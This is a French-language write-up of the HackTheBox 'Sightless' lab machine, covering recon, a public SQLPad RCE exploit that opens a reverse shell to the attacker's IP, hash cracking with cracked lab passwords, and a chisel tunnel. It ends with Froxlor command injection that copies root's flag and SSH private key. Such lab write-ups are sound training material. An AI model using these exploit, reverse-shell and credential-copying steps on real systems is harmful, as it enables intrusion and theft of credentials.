---
description: >-
  Sightless HackTheBox Easy Linux machine writeup covering CVE exploitation and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Sightless HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Sightless" %}

{% hint style="warning" %}
**Skills**:

* SQLPad Explotation
* LINpeas enumeration system
* Cracking Hashes (John)
* Port Forwarding (chisel)
* Froxlor (command injection )
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1359).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1360).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.32 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1361).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (21,22,80)

<figure><img src="../../../.gitbook/assets/image (1362).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,22,21 10.10.11.32 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1365).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (1369).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1364).png" alt=""><figcaption></figcaption></figure>

On trouve un mail potentiel "`sales@sightless.htb`"

<figure><img src="../../../.gitbook/assets/image (1367).png" alt="" width="563"><figcaption></figcaption></figure>

## Vulnerability SQLPad:

{% hint style="info" %}
**SQLPad** est un outil open-source qui permet d'exécuter, de visualiser et de partager Easyment des requêtes SQL via une interface web conviviale. Il est idéal pour les équipes de données ou les développeurs.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (1368).png" alt="" width="563"><figcaption></figcaption></figure>

**`http://sqlpad.sightless.htb`**

<figure><img src="../../../.gitbook/assets/image (1370).png" alt=""><figcaption></figcaption></figure>

**Version vulnérable:**

L'instance à l'adresse [http://sqlpad.sightless.htb](http://sqlpad.sightless.htb) utilise la version 6.10.0, qui présente une vulnérabilité connue.

<figure><img src="../../../.gitbook/assets/image (1371).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/0xRoqeeb/sqlpad-rce-exploit-CVE-2022-0944" %}

**Installation:**

```bash
git clone https://github.com/0xRoqeeb/sqlpad-rce-exploit-CVE-2022-0944
cd sqlpad-rce-exploit-CVE-2022-0944
```

**Exécution de l'exploit:**

```bash
python3 exploit.py http://sqlpad.sightless.htb/ 10.10.14.89 443
```

Nous restons à l'écoute sur le port 443 avec `nc`, et obtenons un accès.

<figure><img src="../../../.gitbook/assets/image (1372).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation: <a href="#elevation-de-privileges" id="elevation-de-privileges"></a>

En accédant à la racine du système, nous trouvons deux utilisateurs : `michael` et `node`, ainsi qu'un script nommé `linpeas.sh`. Ce dernier sert à faire une énumération du système pour détecter des vulnérabilités potentielles.

<figure><img src="../../../.gitbook/assets/image (1373).png" alt=""><figcaption></figcaption></figure>

### **Énumération du Système (**[**LINpeas**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):** <a href="#enumeration-du-systeme-linpeas" id="enumeration-du-systeme-linpeas"></a>

<figure><img src="../../../.gitbook/assets/image (1375).png" alt=""><figcaption></figcaption></figure>

Nous utilisons Linpeas pour la reconnaissance des privilèges et découvrons les mots de passe hachés des utilisateurs `root` et `michael`.

<figure><img src="../../../.gitbook/assets/image (1374).png" alt=""><figcaption></figcaption></figure>

Nous tentons de casser ces mots de passe avec John et le dictionnaire Rockyou :

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Voici les mots de passe récupérés :

`root:blindside`

`michael:insaneclownposse`

<figure><img src="../../../.gitbook/assets/image (1376).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

En nous connectant avec l'utilisateur `michael`, nous obtenons le fichier `user.txt`. Cependant, le mot de passe root semble incorrect.

<figure><img src="../../../.gitbook/assets/image (1377).png" alt=""><figcaption></figcaption></figure>

### **Chisel (redirection de port)**

Nous allons d'abord observer les ports ouverts en interne avec la commande suivante :

```bash
netstat -nltp
```

Nous remarquons que le port **8080** attire notre attention.

<figure><img src="../../../.gitbook/assets/image (2280).png" alt=""><figcaption></figcaption></figure>

En faisant une requête `curl` sur ce port, nous obtenons une page HTML contenant un formulaire de login avec un nom d'utilisateur et un mot de passe.

<figure><img src="../../../.gitbook/assets/image (2281).png" alt=""><figcaption></figcaption></figure>

Pour exposer ce contenu interne vers l'extérieur, nous allons utiliser l'outil **Chisel**. Nous allons transférer le binaire Chisel vers notre machine en utilisant **Python** et **wget** :

```bash
wget http://10.10.15.35:321/chisel

python3 -m http.server 321
```

<figure><img src="../../../.gitbook/assets/image (2282).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous mettons en écoute notre machine attaquante sur le port **8888** :

```bash
chisel server -p 8888 -reverse
```

Sur la machine cible, nous exécutons le script Chisel en mode client pour se connecter à notre machine attaquante sur le port **8888**. Nous redirigeons ainsi le localhost du port **8080** de la victime vers notre port **8081** :

<figure><img src="../../../.gitbook/assets/image (2283).png" alt=""><figcaption></figcaption></figure>

De cette façon, nous avons exposé en externe le service qui tournait en interne sur le port **8080** (**Froxlor**).

<figure><img src="../../../.gitbook/assets/image (2284).png" alt="" width="563"><figcaption></figcaption></figure>

`admin:ForlorfroxAdmin`

{% hint style="info" %}
Froxlor est un panneau de contrôle de gestion d'hébergement web qui permet aux utilisateurs de gérer Easyment leurs serveurs et leurs services d'hébergement. Il fournit une interface conviviale pour la configuration et l'administration des ressources serveur, telles que les domaines, les bases de données, les comptes FTP, et les services de messagerie.
{% endhint %}

**Creation new PHP version :**

Après vous être connecté, accédez à la section « PHP », puis à « Versions PHP-FPM » et créez une nouvelle version. Dans le champ de commande de redémarrage de PHP-FPM, saisissez la commande suivante : `cp /root/root.txt /tmp/root.txt`

<figure><img src="../../../.gitbook/assets/image (1352).png" alt=""><figcaption></figcaption></figure>

Enregistrez la configuration puis allez dans `http://127.0.0.1:8081/admin_settings.php?start=phpfpm`. Désactivez PHP-FPM et enregistrez les modifications, puis réactivez-le et enregistrez à nouveau. Cela déclenchera l'exécution de la commande de copie.

<figure><img src="../../../.gitbook/assets/image (1350).png" alt=""><figcaption></figcaption></figure>

Voilà le fichier, il faut maintenant donner les droits :

<figure><img src="../../../.gitbook/assets/image (1353).png" alt=""><figcaption></figcaption></figure>

Pour procéder, répétez le même processus mais remplacez la commande par :

```bash
chmod 644 /tmp/root.txt
```

### Flag root : )

<figure><img src="../../../.gitbook/assets/image (1356).png" alt=""><figcaption></figcaption></figure>

Pour se connecter, il faut juste copier la clé `id_rsa` (SSH de root) et refaire la procédure pour redonner les permissions:

```bash
cp /root/.ssh/id_rsa /tmp/id_rsa
```

```bash
chmod 644 /tmp/root.txt
```

<figure><img src="../../../.gitbook/assets/image (1357).png" alt=""><figcaption></figcaption></figure>

Ensuite, connectez-vous avec la clé par SSH :

```bash
ssh -i id_rsa root@localhost
```

<figure><img src="../../../.gitbook/assets/image (1358).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1355).png" alt="" width="543"><figcaption></figcaption></figure>
